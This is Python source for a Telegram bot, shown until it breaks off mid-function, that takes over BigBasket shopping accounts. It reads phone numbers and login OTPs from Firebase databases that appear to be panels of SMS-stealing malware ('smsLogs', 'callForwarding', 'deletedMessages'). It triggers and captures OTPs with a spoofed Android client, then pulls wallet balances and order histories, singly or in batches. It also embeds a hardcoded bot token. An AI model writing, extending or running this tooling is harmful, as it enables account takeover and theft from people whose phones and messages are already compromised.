#!/usr/bin/env python3
"""
bot.py — Standalone BigBasket Wallet & Order History Telegram Bot.
deps: pip install -r requirements.txt
"""
import asyncio
import base64
import html
import json
import logging
import os
import random
import re
import sys
import time
import uuid
from dataclasses import dataclass
from datetime import datetime
from typing import List, Optional

import httpx
from curl_cffi import requests as creq
from telegram import InlineKeyboardButton, InlineKeyboardMarkup, Update
from telegram.error import BadRequest, Forbidden, NetworkError, TimedOut
from telegram.ext import (
    Application,
    CallbackQueryHandler,
    CommandHandler,
    ContextTypes,
    MessageHandler,
    filters,
)

# ── Configuration ────────────────────────────────────────────────────────────
_env_tok = (os.environ.get("BOT_TOKEN") or "").strip()
BOT_TOKEN = _env_tok if (_env_tok and _env_tok != "YOUR_BOT_TOKEN_HERE") else "9231874914:AAFpFc30eQigLz6Mt7D3FlBeHcxw_O4D2pQ"
ALLOWED_USER_IDS: list[int] = []  # empty = allow all users
MAX_RECENT_ORDERS = 5
OTP_WAIT_SECS: int = int(os.getenv("OTP_WAIT_SECS", "30"))
OTP_POLL_SECS: float = float(os.getenv("OTP_POLL_SECS", "1.5"))
BATCH_CONCURRENCY: int = int(os.getenv("BATCH_CONCURRENCY", "3"))
MAX_BATCH_SIZE: int = int(os.getenv("MAX_BATCH_SIZE", "50"))

# Custom Telegram Premium Emoji IDs (<tg-emoji emoji-id="...">fallback</tg-emoji>).
# Replace any ID with your own Telegram custom emoji IDs if desired.
# If Telegram rejects a custom emoji ID, safe_send/safe_edit falls back to standard emojis automatically.
PREMIUM_EMOJIS = {
    "wave": "5368324170671202286",
    "phone": "5373001317042101552",
    "otp": "5372981976804366741",
    "wallet": "5373141891321699086",
    "orders": "5373012449597335010",
    "refund": "5372926953978341366",
    "check": "5368324170671202286",
    "warn": "5447644880824181073",
    "search": "5373098009640836781",
}

logging.basicConfig(
    format="%(asctime)s %(levelname)s %(name)s: %(message)s",
    level=logging.INFO,
)
logging.getLogger("httpx").setLevel(logging.WARNING)
log = logging.getLogger("bb_tg_bot")

BASE = "https://www.bigbasket.com"
IMPERSONATE = "chrome120"

PROFILES = [
    {"make": "Samsung", "model": "SM-A536E",  "os": "13", "res": "1080X2400", "dpi": 440},
    {"make": "Google",  "model": "Pixel 7",   "os": "14", "res": "1080X2400", "dpi": 416},
    {"make": "OnePlus", "model": "IN2023",    "os": "13", "res": "1440X3168", "dpi": 526},
    {"make": "Xiaomi",  "model": "2201117TG", "os": "12", "res": "1080X2400", "dpi": 440},
    {"make": "OPPO",    "model": "CPH2381",   "os": "12", "res": "1080X2412", "dpi": 480},
]

_CUSTOM_EMOJI_STRIP_RE = re.compile(r"<tg-emoji[^>]*>(.*?)</tg-emoji>", re.DOTALL)


class BBError(Exception):
    """User-friendly BigBasket API error."""


def rand_hex(n: int) -> str:
    return "".join(random.choices("0123456789abcdef", k=n))


def decode_jwt(token: str) -> dict:
    try:
        p = token.split(".")[1]
        p += "=" * (4 - len(p) % 4)
        return json.loads(base64.urlsafe_b64decode(p))
    except Exception:
        return {}


def strip_html(text: str) -> str:
    return re.sub(r"<[^>]+>", " ", str(text or "")).replace("&nbsp;", " ").strip()


def fmt_rupee(val) -> str:
    if val is None or val == "":
        return "₹0"
    try:
        f = float(val)
        return f"₹{int(f)}" if f.is_integer() else f"₹{f:.2f}"
    except Exception:
        return f"₹{val}"


def format_order_date(order: dict) -> str:
    raw = str(order.get("created_on") or "").strip()
    if raw:
        for fmt in (
            "%Y-%m-%d %H:%M:%S",
            "%Y-%m-%dT%H:%M:%S",
            "%Y-%m-%dT%H:%M:%S.%f",
            "%Y-%m-%d",
            "%d-%m-%Y %H:%M:%S",
            "%d-%m-%Y",
        ):
            try:
                return datetime.strptime(raw[:19], fmt).strftime("%d %b %Y")
            except ValueError:
                continue
        m = re.match(r"^(\d{4}-\d{2}-\d{2})", raw)
        if m:
            try:
                return datetime.strptime(m.group(1), "%Y-%m-%d").strftime("%d %b %Y")
            except ValueError:
                pass
    hdr = strip_html((order.get("header_details") or {}).get("msg") or "")
    return hdr or raw or "-"


def extract_refund_summary(order: dict) -> Optional[str]:
    """Return per-order refund/return amount(s) (e.g. '₹100') if any, else None."""
    amounts: List[str] = []
    seen_vals: set[str] = set()

    def add_amt(val):
        s = fmt_rupee(val)
        if s not in seen_vals:
            seen_vals.add(s)
            amounts.append(s)

    for key in ("refund_amount", "refunded_amount", "return_amount", "returned_amount"):
        val = order.get(key)
        if val not in (None, "", 0, 0.0, "0", "0.0"):
            add_amt(val)

    rd = order.get("refund_details")
    if isinstance(rd, dict):
        amt = rd.get("amount") or rd.get("refund_amount")
        if amt not in (None, "", 0, 0.0, "0", "0.0"):
            add_amt(amt)

    if amounts:
        return ", ".join(amounts)

    texts: List[str] = []
    if order.get("refund_msg_detail"):
        texts.append(strip_html(order["refund_msg_detail"]))

    for m in order.get("communication_msg_list") or []:
        if not isinstance(m, dict):
            continue
        desc = strip_html(m.get("description") or "")
        title = strip_html(m.get("title") or "")
        combined = f"{title}: {desc}" if title and desc else (desc or title)
        if any(k in combined.lower() for k in ("refund", "return", "credited", "reversed")):
            texts.append(combined)

    fallback_msgs: List[str] = []
    for txt in texts:
        found = re.findall(r"(?:₹|rs\.?|inr)\s*([0-9]+(?:\.[0-9]+)?)", txt, re.I)
        if found:
            for num in found:
                add_amt(num)
        else:
            clean = re.sub(r"\s+", " ", txt).strip()
            if clean and clean.lower() not in seen_vals:
                seen_vals.add(clean.lower())
                fallback_msgs.append(clean)

    if amounts:
        return ", ".join(amounts)
    if fallback_msgs:
        return "; ".join(fallback_msgs)
    return None


class BBClient:
    def __init__(self):
        self.s = creq.Session(impersonate=IMPERSONATE)
        self.profile = random.choice(PROFILES)
        self.device_id = rand_hex(16)
        self.bb_token: Optional[str] = None
        self.ref_id: Optional[str] = None
        self.mobile: Optional[str] = None
        self.auth_cookies: dict = {}
        self.headers = {
            "User-Agent": f"BB Android/v8.47.0/os {self.profile['os']}",
            "Content-Type": "application/json",
            "Accept": "application/json, text/plain, */*",
            "Accept-Encoding": "gzip, deflate, br",
            "x-channel": "BB-Android",
            "x-tcp-device-version": "android_8.47.0_25119810",
            "x-tcp-platform": "native",
            "x-entry-context": "bb-b2c",
            "x-entry-context-id": "100",
            "x-bucket-id": "36",
            "x-device-id": self.device_id,
            "x-device-model": f"{self.profile['make']} {self.profile['model']}",
            "x-is-debug": "false",
            "x-pharma": "true",
            "x-retry": "0",
            "x-integrated-fc-door-visible": "false",
            "x-tracker": str(uuid.uuid4()),
            "common-client-static-version": "107",
        }

    def _req_headers(self, post: bool = False) -> dict:
        h = self.headers.copy()
        h["x-tracker"] = str(uuid.uuid4())
        h["do_not_override_headers"] = "{X-Entry-context-id: 100, X-Entry-context: bb-b2c}"
        csurf = self.s.cookies.get("csurftoken") or ""
        csrf = self.s.cookies.get("csrftoken") or ""
        if csurf:
            h["x-csurftoken"] = csurf
        if post:
            h["x-csrftoken"] = csrf or csurf
        return h

    def register_and_warmup(self):
        p = {
            "imei": "02:00:00:00:00:00",
            "device_id": self.device_id,
            "city_id": "1",
            "properties": json.dumps({
                "platform": "java",
                "os_name": "android",
                "os_version": self.profile["os"],
                "app_version": "8.47.0",
                "device_make": self.profile["make"],
                "device_model": self.profile["model"],
                "screen_resolution": self.profile["res"],
                "screen_dpi": self.profile["dpi"],
            }),
        }
        h = self._req_headers()
        h["Content-Type"] = "application/x-www-form-urlencoded"
        try:
            self.s.post(f"{BASE}/mapi/v4.2.0/register/device/", data=p, headers=h, timeout=15)
            time.sleep(1.5)
            self.s.get(
                f"{BASE}/ui-svc/v2/header/?send_door_info=true&app_launch=true",
                headers=self._req_headers(),
                timeout=20,
            )
            time.sleep(1.0)
        except Exception as e:
            raise BBError(f"Session warmup failed: {e}")

    def send_otp(self, mobile: str) -> str:
        self.mobile = mobile.strip()
        self.register_and_warmup()
        try:
            r = self.s.post(
                f"{BASE}/member-tdl/v3/member/otp/",
                headers=self._req_headers(),
                json={"identifier": self.mobile, "referrer": "unified_login"},
                timeout=25,
            )
        except Exception as e:
            raise BBError(f"Network error while sending OTP: {e}")

        if r.status_code != 200:
            raise BBError(f"Send OTP failed (HTTP {r.status_code}): {r.text[:180]}")

        try:
            data = r.json() or {}
        except Exception:
            raise BBError("Send OTP returned invalid JSON.")

        ref_id = data.get("refId") or data.get("ref_id")
        if not ref_id:
            raise BBError("Send OTP succeeded but no refId was returned.")
        self.ref_id = ref_id
        return ref_id

    def verify_otp(self, otp: str):
        if not self.mobile or not self.ref_id:
            raise BBError("OTP session expired. Please start a new search.")
        try:
            r = self.s.post(
                f"{BASE}/member-tdl/v3/member/unified-login/",
                headers=self._req_headers(),
                json={"mobile_no": self.mobile, "mobile_no_otp": otp.strip(), "refId": self.ref_id},
                timeout=25,
            )
        except Exception as e:
            raise BBError(f"Network error while verifying OTP: {e}")

        if r.status_code != 200:
            msg = r.text[:200]
            try:
                err_json = r.json()
                errs = err_json.get("errors") or []
                if errs and isinstance(errs, list):
                    msg = errs[0].get("msg") or errs[0].get("display_msg") or msg
            except Exception:
                pass
            raise BBError(f"OTP verification failed (HTTP {r.status_code}): {msg}")

        try:
            data = r.json() or {}
        except Exception:
            raise BBError("OTP verification returned invalid JSON.")

        if "bb_token" not in data:
            raise BBError("Login failed: no session token returned.")

        self.bb_token = data["bb_token"]
        self.auth_cookies = {"BBAUTHTOKEN": self.bb_token}
        self.s.cookies.set("BBAUTHTOKEN", f'"{self.bb_token}"', domain=".bigbasket.com")
        if data.get("tdl_token"):
            self.auth_cookies["TDLTOKEN"] = data["tdl_token"]
            self.s.cookies.set("TDLTOKEN", f'"{data["tdl_token"]}"', domain=".bigbasket.com")
        if data.get("visitor_id"):
            self.auth_cookies["_bb_vid"] = data["visitor_id"]
            self.s.cookies.set("_bb_vid", f'"{data["visitor_id"]}"', domain=".bigbasket.com")
        if data.get("m_id"):
            self.auth_cookies["_bb_mid"] = data["m_id"]
            self.s.cookies.set("_bb_mid", f'"{data["m_id"]}"', domain=".bigbasket.com")
        else:
            mid = decode_jwt(self.bb_token).get("mid")
            if mid:
                mid_b64 = base64.b64encode(str(mid).encode()).decode()
                self.auth_cookies["_bb_mid"] = mid_b64
                self.s.cookies.set("_bb_mid", f'"{mid_b64}"', domain=".bigbasket.com")
        if data.get("customer_hash"):
            self.auth_cookies["customer_hash"] = data["customer_hash"]
            self.s.cookies.set("customer_hash", f'"{data["customer_hash"]}"', domain=".bigbasket.com")
        self.auth_cookies["_bb_source"] = "app"
        self.auth_cookies["is_global"] = "0"
        self.auth_cookies["_bb_cid"] = "18"
        self.s.cookies.set("_bb_source", '"app"', domain=".bigbasket.com")
        self.s.cookies.set("is_global", '"0"', domain=".bigbasket.com")
        self.s.cookies.set("_bb_cid", '"18"', domain=".bigbasket.com")

        try:
            self.s.get(f"{BASE}/ui-svc/v1/member/details", headers=self._req_headers(), timeout=20)
        except Exception:
            pass
        time.sleep(0.8)

    def wallet(self) -> dict:
        try:
            r = self.s.get(f"{BASE}/wallet/v1/details", headers=self._req_headers(), timeout=25)
        except Exception as e:
            raise BBError(f"Wallet network error: {e}")
        if r.status_code != 200:
            raise BBError(f"Wallet fetch failed (HTTP {r.status_code})")
        try:
            return r.json() or {}
        except Exception:
            raise BBError("Wallet returned invalid JSON.")

    def _bb_vps_cookies(self) -> dict:
        merged = {}
        try:
            for k, v in self.s.cookies.get_dict().items():
                merged[k] = str(v).strip('"')
        except Exception:
            pass
        merged.update(self.auth_cookies)
        return merged

    def _bb_vps_headers(self, cookies: dict, post: bool = True) -> dict:
        h = {
            "user-agent": "BB Android/v8.43.0/os 12",
            "x-channel": "BB-Android",
            "x-device-id": self.device_id,
            "x-device-model": f"{self.profile['make']} {self.profile['model']}",
            "x-is-debug": "false",
            "x-integrated-fc-door-visible": "true",
            "x-pharma": "true",
            "common-client-static-version": "104",
            "x-tcp-device-version": "android_8.43.0_25117910",
            "x-tcp-platform": "native",
            "x-tracker": str(uuid.uuid4()),
            "x-retry": "0",
            "x-csurftoken": cookies.get("csurftoken", ""),
            "do_not_override_headers": "{X-Entry-context-id: 100, X-Entry-context: bb-b2c}",
            "x-entry-context-id": "100",
            "x-entry-context": "bb-b2c",
            "x-bucket-id": "29",
            "content-type": "application/json",
            "accept-encoding": "gzip",
            "cookie": ";".join(f'{k}="{v}"' for k, v in cookies.items()),
        }
        if post:
            h["x-csrftoken"] = cookies.get("csrftoken", "")
        return h

    def fetch_orders(self, page: int = 1) -> List[dict]:
        payload = {
            "ec_ids": ["100", "10"],
            "page": int(page),
            "context": "all",
            "group_by": "po",
            "old_system_orders": True,
            "request_type": "my_orders",
            "sort_by": "creation_date",
            "modifications": True,
            "exchange_order_supported": True,
            "additional_query_params": None,
            "identifier": "bigbasket",
        }
        data_str = json.dumps(payload)
        cookies = self._bb_vps_cookies()

        last_err = "Unknown error"
        for attempt in (1, 2):
            try:
                r = creq.post(
                    f"{BASE}/self-service-svc/v2/order-listing/",
                    headers=self._bb_vps_headers(cookies, post=True),
                    data=data_str,
                    timeout=25,
                )
                for k, v in r.cookies.get_dict().items():
                    cookies[k] = str(v).strip('"')
            except Exception as e:
                last_err = str(e)
                time.sleep(1.5)
                continue

            if r.status_code == 200:
                try:
                    data = r.json() or {}
                except Exception:
                    raise BBError("Order list returned invalid JSON.")
                out = []
                for po in data.get("orders") or []:
                    for o in po.get("orders") or []:
                        if not isinstance(o, dict):
                            continue
                        st = str(o.get("status") or "").lower()
                        dst = str(o.get("display_status") or "").lower()
                        if st == "complete" or dst in ("complete", "delivered"):
                            out.append(o)
                out.sort(key=lambda o: o.get("created_on") or "", reverse=True)
                return out

            xerr = r.headers.get("x_error_reason", "-")
            last_err = f"HTTP {r.status_code} (reason={xerr})"
            if r.status_code == 403 and attempt == 1:
                try:
                    rc = creq.get(
                        f"{BASE}/ui-svc/v1/member/details",
                        headers=self._bb_vps_headers(cookies, post=False),
                        timeout=25,
                    )
                    for k, v in rc.cookies.get_dict().items():
                        cookies[k] = str(v).strip('"')
                except Exception:
                    pass
            time.sleep(1.5)

        raise BBError(f"Order fetch failed: {last_err}")


# ── Firebase Multi-Login Input Parser & Async RTDB Client ────────────────────
_URL_RE = re.compile(r"^https?://[^\s/$.?#].[^\s]*$", re.I)
_EXTRACT_URL_RE = re.compile(r"(https?://[^\s,<>\"']+)", re.I)
_FWD_HEADER_RE = re.compile(r"\[\d{1,2}[./-]\d{1,2}[./-]\d{2,4}\s+\d{1,2}:\d{2}(?::\d{2})?\]")
_AMOUNT_LINE_RE = re.compile(r"(?:^|\s)amount\s*\(|^\s*(?:total|wallet|promo|balance)\s*[:\-]", re.I)


@dataclass
class ParsePairsResult:
    pairs: list[tuple[str, str]]
    skipped_lines: list[str]


def _is_noise_line(line: str) -> bool:
    s = line.strip()
    if not s:
        return True
    if _FWD_HEADER_RE.search(s):
        return True
    if _AMOUNT_LINE_RE.search(s):
        return True
    if set(s) <= set("━─-=*_• "):
        return True
    return False


def _clean_device_id(line: str) -> Optional[str]:
    """Strip leading/trailing emojis, symbols, or '(N hits)' notes and extract a clean device ID."""
    s = line.strip()
    if not s or _is_noise_line(s) or _EXTRACT_URL_RE.search(s):
        return None
    s = re.sub(r"\s*\([^)]*\)\s*$", "", s).strip()
    s = re.sub(r"^[^\w]+", "", s)
    s = re.sub(r"[^\w\-]+$", "", s)
    if not s:
        return None
    parts = s.split()
    if len(parts) == 1:
        return parts[0]
    if len(parts) == 2 and parts[0].lower().rstrip(":") in ("device", "id", "dev", "device_id"):
        return parts[1]
    return None


def parse_firebase_pairs(text: str) -> ParsePairsResult:
    """
    Parse one or more (firebase_url, device_id) pairs.
    Supports:
      - 1 URL followed by 1 or multiple device IDs (even with '(N hits)' suffixes)
      - Inline 'URL device_id' pairs
      - Forwarded Fireline messages with emojis and timestamp/amount lines
    """
    pairs: list[tuple[str, str]] = []
    skipped: list[str] = []

    raw_lines = [ln.strip() for ln in text.splitlines() if ln.strip()]
    i = 0
    while i < len(raw_lines):
        line = raw_lines[i]
        m = _EXTRACT_URL_RE.search(line)
        if m:
            url = m.group(1).rstrip("/")
            after_url = line[m.end():].strip(" ,|\t")
            inline_dev = _clean_device_id(after_url) if after_url else None
            if inline_dev:
                pairs.append((url, inline_dev))
                i += 1
                continue

            found_any = False
            j = i + 1
            while j < len(raw_lines):
                nxt = raw_lines[j]
                if _EXTRACT_URL_RE.search(nxt):
                    break
                if _is_noise_line(nxt):
                    j += 1
                    continue
                cand = _clean_device_id(nxt)
                if cand:
                    pairs.append((url, cand))
                    found_any = True
                    j += 1
                    continue
                break

            if found_any:
                i = j
                continue

            skipped.append(f"{url} (missing device ID)")
            i += 1
            continue

        if not _is_noise_line(line):
            skipped.append(line)
        i += 1

    return ParsePairsResult(pairs=pairs, skipped_lines=skipped)


BB_OTP_RE = re.compile(
    r"(?:\b(\d{4,6})\b(?=.*?(?:bigbasket|big\s*basket|tata\s*neu|tata\s*digital))"
    r"|(?:bigbasket|big\s*basket|tata\s*neu|tata\s*digital).*?(?:otp|code|pin|password)\D{0,25}\b(\d{4,6})\b)",
    re.I,
)
BB_SENDER_RE = re.compile(r"(?:bigb|bbask|bgbsk|tatabb|tatane)", re.I)
_OTHER_APP_RE = re.compile(
    r"(?:jiomart|flipkart|amazon|swiggy|zomato|blinkit|zepto|meesho|myntra|paytm|phonepe|gpay)",
    re.I,
)
_GENERIC_OTP_CTX_RE = re.compile(r"(?:otp|verification|verify|passcode|login)", re.I)
_OTP_DIGITS_RE = re.compile(r"\b(\d{4,6})\b")

PANEL_ROOTS = [
    {"path": "clients",                  "msg": "messages/{id}"},
    {"path": "registeredDevices",        "msg": "smsLogs/{id}"},
    {"path": "callForwarding",           "msg": "smsLogs/{id}"},
    {"path": "Verify_Device",            "msg": "messages/{id}"},
    {"path": "user_data",                "msg": "user_sms/{id}"},
    {"path": "All_Users/CallForwarding", "msg": "user_sms/{id}"},
    {"path": "users",                    "msg": "messages/{id}"},
    {"path": "devices",                  "msg": "messages/{id}"},
    {"path": "All_User/commands",        "msg": "messages/{id}"},
    {"path": "bookings",                 "msg": "messages/{id}"},
]
MSG_ROOTS = ["messages", "smsLogs", "user_sms", "deletedMessages"]

_SA = r"(?:Number|नंबर|Nambhar|नम्बर|No\.?|Num)"
PHONE_PATTERNS = [
    re.compile(rf"(?:Jio|JIO|Airtel|AIRTEL|Vi|VI|Vodafone|VODAFONE|Idea|IDEA|BSNL|MTNL|Docomo|Tata|Reliance|Telenor|Uninor|Videocon)\s+{_SA}\s*[:\-]?\s*([6-9][0-9]{{9}})", re.I),
    re.compile(rf"(?:नंबर|नम्बर)\s*[:\-]?\s*([6-9][0-9]{{9}})"),
    re.compile(rf"(?:your\s+)?(?:mobile|mob\.?|phone|contact|user|a\/c|ac)\s+(?:no\.?|number|num|नंबर)?\s*[\:\-\(\[]*\s*(\+?91[-\s]?[6-9][0-9]{{9}})", re.I),
    re.compile(rf"(?:your\s+)?(?:mobile|mob\.?|phone|contact|user|a\/c|ac)\s+(?:no\.?|number|num|नंबर)?\s*[\:\-\(\[]*\s*([6-9][0-9]{{9}})", re.I),
    re.compile(rf"Number\s*[:\-]?\s*([6-9][0-9]{{9}})", re.I),
    re.compile(rf"registered\s+(?:mobile\s+)?(?:number|no\.?)\s*[:\-]?\s*([6-9][0-9]{{9}})", re.I),
    re.compile(r"(\+91[-\s]?[6-9][0-9]{9})"),
    re.compile(r"(?:\b91)([6-9][0-9]{9})\b"),
    re.compile(r"(?<!\d)([6-9][0-9]{9})(?!\d)"),
]
_GENERIC_START = 6
_THIRD_PARTY_RE = re.compile(
    r"(?:missed\s+call|available\s+to\s+take\s+calls|call\s+rider|rider|delivery|"
    r"courier|driver|executive|helpline|customer\s*care|toll\s*free|support|"
    r"whatsapp|dial\s+\+?91|call\s+\+?91|contact\s+\+?91|spam|promo|offer|reward|loan|cashback)",
    re.I,
)
_OTHER_PERSON_RE = re.compile(
    r"(?:family\s+member|loved\s+one|your\s+friend|for\s+them|someone\s+you\s+know)",
    re.I,
)

_fb_sess: Optional[httpx.AsyncClient] = None


async def fb_session() -> httpx.AsyncClient:
    global _fb_sess
    if _fb_sess is None or _fb_sess.is_closed:
        _fb_sess = httpx.AsyncClient(
            headers={"User-Agent": "Mozilla/5.0", "Accept": "application/json"},
            timeout=10.0,
            verify=False,
            limits=httpx.Limits(max_connections=60, max_keepalive_connections=20),
        )
    return _fb_sess


async def fb_close() -> None:
    global _fb_sess
    if _fb_sess is not None and not _fb_sess.is_closed:
        try:
            await _fb_sess.aclose()
        except Exception:
            pass
        _fb_sess = None


async def fb_get(url: str, params: Optional[dict] = None, timeout: float = 8.0):
    s = await fb_session()
    try:
        r = await s.get(url, params=params, timeout=timeout)
        if r.status_code == 200:
            return r.json()
    except Exception:
        pass
    return None


def _valid_10(raw: str) -> Optional[str]:
    d = re.sub(r"[^\d]", "", raw)
    if len(d) == 10 and d[0] in "6789" and len(set(d)) > 2:
        return d
    if len(d) == 12 and d.startswith("91") and d[2] in "6789" and len(set(d[2:])) > 2:
        return d[2:]
    return None


def _match_pattern(pat: re.Pattern, idx: int, text: str) -> Optional[str]:
    m = pat.search(text)
    if not m or not m.group(1):
        return None
    if _OTHER_PERSON_RE.search(text):
        return None
    if idx >= _GENERIC_START and _THIRD_PARTY_RE.search(text):
        return None
    return _valid_10(m.group(1))


def extract_phone(text: str) -> Optional[str]:
    if not text:
        return None
    for idx, p in enumerate(PHONE_PATTERNS):
        d = _match_pattern(p, idx, text)
        if d:
            return d
    return None


def device_phone(dev: dict) -> Optional[str]:
    if not isinstance(dev, dict):
        return None
    for key in ("mobNo", "phone", "phoneNumber", "mobile", "cleanPhone", "cleanNumber", "rawNumber", "number", "sim"):
        mob = dev.get(key)
        if mob and isinstance(mob, (str, int)):
            s = str(mob).strip()
            if s not in ("—", "-", "", "None", "null", "undefined", "true", "false", "0"):
                c = re.sub(r"[^\d]", "", s)
                if len(c) == 10 and c[0] in "6789":
                    return c
                if len(c) == 12 and c.startswith("91") and c[2] in "6789":
                    return c[2:]
                if len(c) >= 10 and c[-10] in "6789":
                    return c[-10:]
    sims = dev.get("sims")
    if sims:
        lst = sims if isinstance(sims, list) else (list(sims.values()) if isinstance(sims, dict) else [])
        for s in lst:
            if isinstance(s, dict):
                for pk in ("phoneNumber", "number", "phone", "mobNo", "mobile"):
                    p = s.get(pk)
                    if p:
                        c = re.sub(r"[^\d]", "", str(p))
                        if len(c) == 10 and c[0] in "6789":
                            return c
                        if len(c) == 12 and c.startswith("91") and c[2] in "6789":
                            return c[2:]
                        if len(c) >= 10 and c[-10] in "6789":
                            return c[-10:]
    return None


def sms_list(node) -> list[dict]:
    if not node:
        return []
    if isinstance(node, dict):
        return [v for v in node.values() if isinstance(v, dict)]
    if isinstance(node, list):
        return [v for v in node if isinstance(v, dict)]
    return []


def msg_body(m: dict) -> str:
    return str(m.get("message") or m.get("body") or m.get("text") or "").strip()


async def locate_device(base_url: str, dev_id: str, abort_event: Optional[asyncio.Event] = None) -> dict:
    base = base_url.rstrip("/")
    out: dict = {"meta": None, "msg_path": None, "msg_node": None}

    for cfg in PANEL_ROOTS:
        if abort_event and abort_event.is_set():
            return out

        node = await fb_get(f"{base}/{cfg['path']}/{dev_id}.json")
        if isinstance(node, dict):
            out["meta"] = node
            msg_path = cfg["msg"].replace("{id}", dev_id)
            out["msg_path"] = msg_path
            out["msg_node"] = await fb_get(
                f"{base}/{msg_path}.json",
                params={"orderBy": '"$key"', "limitToLast": "50"},
            )
            return out

        container = await fb_get(f"{base}/{cfg['path']}.json")
        if isinstance(container, dict) and dev_id in container and isinstance(container[dev_id], dict):
            out["meta"] = container[dev_id]
            for mr in MSG_ROOTS:
                node_msg = await fb_get(
                    f"{base}/{mr}/{dev_id}.json",
                    params={"orderBy": '"$key"', "limitToLast": "50"},
                )
                if isinstance(node_msg, dict):
                    out["msg_path"] = f"{mr}/{dev_id}"
                    out["msg_node"] = node_msg
                    return out
            out["msg_path"] = cfg["msg"].replace("{id}", dev_id)
            out["msg_node"] = await fb_get(
                f"{base}/{out['msg_path']}.json",
                params={"orderBy": '"$key"', "limitToLast": "50"},
            )
            return out

    return out


async def find_phone(base_url: str, dev_id: str, meta: Optional[dict]) -> Optional[str]:
    if meta:
        p = device_phone(meta)
        if p:
            return p

    base = base_url.rstrip("/")
    for mr in MSG_ROOTS:
        node = await fb_get(
            f"{base}/{mr}/{dev_id}.json",
            params={"orderBy": '"$key"', "limitToLast": "150"},
        )
        msgs = sms_list(node)
        if not msgs:
            continue
        bodies = [msg_body(m) for m in reversed(msgs)]
        for idx, pat in enumerate(PHONE_PATTERNS):
            counts: dict[str, int] = {}
            for body in bodies:
                if not body:
                    continue
                p = _match_pattern(pat, idx, body)
                if p:
                    counts[p] = counts.get(p, 0) + 1
            if counts:
                return max(counts, key=counts.__getitem__)

    return extract_phone(dev_id)


def _msg_keys(node) -> set:
    return set(node.keys()) if isinstance(node, dict) else set()


async def snapshot_msg_keys(base_url: str, dev_id: str, msg_path: Optional[str]) -> tuple[Optional[str], set]:
    base = base_url.rstrip("/")
    if msg_path:
        existing = await fb_get(
            f"{base}/{msg_path}.json",
            params={"orderBy": '"$key"', "limitToLast": "20"},
        )
        return msg_path, _msg_keys(existing)

    for mr in MSG_ROOTS:
        existing = await fb_get(
            f"{base}/{mr}/{dev_id}.json",
            params={"orderBy": '"$key"', "limitToLast": "20"},
        )
        if isinstance(existing, dict):
            return f"{mr}/{dev_id}", _msg_keys(existing)

    return None, set()


def _find_otp_in_node(node, skip_keys: set) -> Optional[str]:
    if not isinstance(node, dict):
        return None
    for k, m in reversed(list(node.items())):
        if k in skip_keys or not isinstance(m, dict):
            continue
        body = msg_body(m)
        sender = str(m.get("sender") or m.get("from") or m.get("address") or "")
        mm = BB_OTP_RE.search(body)
        if mm:
            return mm.group(1) or mm.group(2)
        if BB_SENDER_RE.search(sender):
            dm = _OTP_DIGITS_RE.search(body)
            if dm:
                return dm.group(1)
        if _GENERIC_OTP_CTX_RE.search(body) and not _OTHER_APP_RE.search(body):
            dm = _OTP_DIGITS_RE.search(body)
            if dm:
                return dm.group(1)
    return None


async def wait_for_otp(
    base_url: str,
    msg_path: str,
    before_keys: set,
    abort_event: Optional[asyncio.Event] = None,
) -> Optional[str]:
    base = base_url.rstrip("/")
    deadline = time.time() + OTP_WAIT_SECS
    while time.time() < deadline:
        if abort_event:
            if abort_event.is_set():
                return None
            try:
                await asyncio.wait_for(abort_event.wait(), timeout=OTP_POLL_SECS)
                return None
            except asyncio.TimeoutError:
                pass
        else:
            await asyncio.sleep(OTP_POLL_SECS)

        node = await fb_get(
            f"{base}/{msg_path}.json",
            params={"orderBy": '"$key"', "limitToLast": "20"},
        )
        otp = _find_otp_in_node(node, before_keys)
        if otp:
            return otp
    return None


# ── Telegram Helpers & Handlers ──────────────────────────────────────────────
def esc(v) -> str:
    return html.escape(str(v or ""))


def pe(key: str, fallback: str) -> str:
    """Render a Telegram custom premium emoji tag with automatic fallback."""
    eid = PREMIUM_EMOJIS.get(key)
    if eid:
        return f'<tg-emoji emoji-id="{esc(eid)}">{esc(fallback)}</tg-emoji>'
    return esc(fallback)


def strip_premium_emojis(text: str) -> str:
    return _CUSTOM_EMOJI_STRIP_RE.sub(r"\1", text)


def is_authorized(user_id: int) -> bool:
    return not ALLOWED_USER_IDS or user_id in ALLOWED_USER_IDS


def parse_mobile(text: str) -> Optional[str]:
    digits = re.sub(r"\D", "", text or "")
    if len(digits) == 12 and digits.startswith("91"):
        digits = digits[2:]
    elif len(digits) == 11 and digits.startswith("0"):
        digits = digits[1:]
    if re.fullmatch(r"[6-9]\d{9}", digits):
        return digits
    return None


def parse_otp(text: str) -> Optional[str]:
    digits = re.sub(r"\D", "", text or "")
    if 4 <= len(digits) <= 8:
        return digits
    return None


def main_menu_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [
            InlineKeyboardButton("⚡ Single Check", callback_data="mode_single"),
            InlineKeyboardButton("🔥 Multiple Check", callback_data="mode_multi"),
        ]
    ])


def another_search_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [
            InlineKeyboardButton("🔍 Another Search", callback_data="new_search"),
            InlineKeyboardButton("🔥 Multiple Check", callback_data="mode_multi"),
        ],
        [InlineKeyboardButton("🏡 Main Menu", callback_data="main_menu")],
    ])


def post_multi_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup([
        [
            InlineKeyboardButton("♻️ Scan More (Multi)", callback_data="mode_multi"),
            InlineKeyboardButton("⚡ Single Check", callback_data="mode_single"),
        ],
        [InlineKeyboardButton("🏡 Main Menu", callback_data="main_menu")],
    ])


def cancel_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(
        [[InlineKeyboardButton("✖ Cancel", callback_data="cancel_search")]]
    )


def running_abort_kb() -> InlineKeyboardMarkup:
    return InlineKeyboardMarkup(
        [[InlineKeyboardButton("🛑 Abort Scan", callback_data="abort_multi")]]
    )


async def safe_send(target, text: str, reply_markup=None):
    try:
        return await target.reply_text(
            text,
            parse_mode="HTML",
            reply_markup=reply_markup,
            disable_web_page_preview=True,
        )
    except BadRequest as e:
        err = str(e).lower()
        if "custom_emoji" in err or "emoji" in err or "parse" in err:
            log.warning("Custom emoji rejected, falling back to plain emoji: %s", e)
            return await target.reply_text(
                strip_premium_emojis(text),
                parse_mode="HTML",
                reply_markup=reply_markup,
                disable_web_page_preview=True,
            )
        raise


async def safe_send_chat(ctx: ContextTypes.DEFAULT_TYPE, chat_id: int, text: str, reply_markup=None):
    try:
        return await ctx.bot.send_message(
            chat_id=chat_id,
            text=text,
            parse_mode="HTML",
            reply_markup=reply_markup,
